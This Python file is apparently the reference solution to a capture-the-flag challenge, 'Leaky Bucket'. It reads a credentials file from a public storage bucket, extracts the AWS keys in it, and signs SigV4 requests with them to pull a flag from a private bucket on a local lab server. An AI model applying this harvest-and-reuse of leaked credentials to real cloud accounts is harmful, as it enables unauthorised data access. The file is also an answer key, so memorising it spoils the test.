"""Reference solve for Leaky Bucket."""

import hashlib
import hmac
import os
import re
import sys
import urllib.parse
import urllib.request
from datetime import datetime, timezone

BASE_URL = (
    sys.argv[1]
    if len(sys.argv) > 1
    else os.environ.get("BASE_URL", "http://127.0.0.1:8080")
).rstrip("/")

REGION = "us-east-1"
SERVICE = "s3"

PUBLIC_BUCKET = "leaky-bucket"
PRIVATE_BUCKET = "leaky-bucket-vault"
FLAG_KEY = "private/flag.txt"


def fetch(url: str, headers: dict | None = None) -> str:
    request = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(request, timeout=10) as response:
        return response.read().decode()


def _sign(key: bytes, message: str) -> bytes:
    return hmac.new(key, message.encode(), hashlib.sha256).digest()


def _signing_key(secret_key: str, date: str) -> bytes:
    key = _sign(("AWS4" + secret_key).encode(), date)
    key = _sign(key, REGION)
    key = _sign(key, SERVICE)
    return _sign(key, "aws4_request")


def signed_get(url: str, access_key: str, secret_key: str) -> str:
    """GET an object with a SigV4 header signature."""
    parts = urllib.parse.urlsplit(url)
    host = parts.netloc
    path = parts.path or "/"

    now = datetime.now(timezone.utc)
    amz_date = now.strftime("%Y%m%dT%H%M%SZ")
    date = now.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(b"").hexdigest()

    canonical_headers = (
        f"host:{host}\n"
        f"x-amz-content-sha256:{payload_hash}\n"
        f"x-amz-date:{amz_date}\n"
    )
    signed_headers = "host;x-amz-content-sha256;x-amz-date"
    canonical_request = "\n".join(
        ["GET", path, "", canonical_headers, signed_headers, payload_hash]
    )

    scope = f"{date}/{REGION}/{SERVICE}/aws4_request"
    string_to_sign = "\n".join(
        [
            "AWS4-HMAC-SHA256",
            amz_date,
            scope,
            hashlib.sha256(canonical_request.encode()).hexdigest(),
        ]
    )
    signature = hmac.new(
        _signing_key(secret_key, date),
        string_to_sign.encode(),
        hashlib.sha256,
    ).hexdigest()

    authorization = (
        f"AWS4-HMAC-SHA256 Credential={access_key}/{scope}, "
        f"SignedHeaders={signed_headers}, Signature={signature}"
    )
    return fetch(
        url,
        {
            # The gateway preserves this Host for signature verification.
            "Host": host,
            "x-amz-content-sha256": payload_hash,
            "x-amz-date": amz_date,
            "Authorization": authorization,
        },
    )


def main() -> None:
    note = fetch(f"{BASE_URL}/{PUBLIC_BUCKET}/staff/credentials.txt")

    access_key = re.search(r"AWS_ACCESS_KEY_ID\s*=\s*(\S+)", note)
    secret_key = re.search(r"AWS_SECRET_ACCESS_KEY\s*=\s*(\S+)", note)
    if not access_key or not secret_key:
        raise SystemExit("could not find credentials in the handover note")

    flag = signed_get(
        f"{BASE_URL}/{PRIVATE_BUCKET}/{FLAG_KEY}",
        access_key.group(1),
        secret_key.group(1),
    )
    print(flag.strip())


if __name__ == "__main__":
    main()
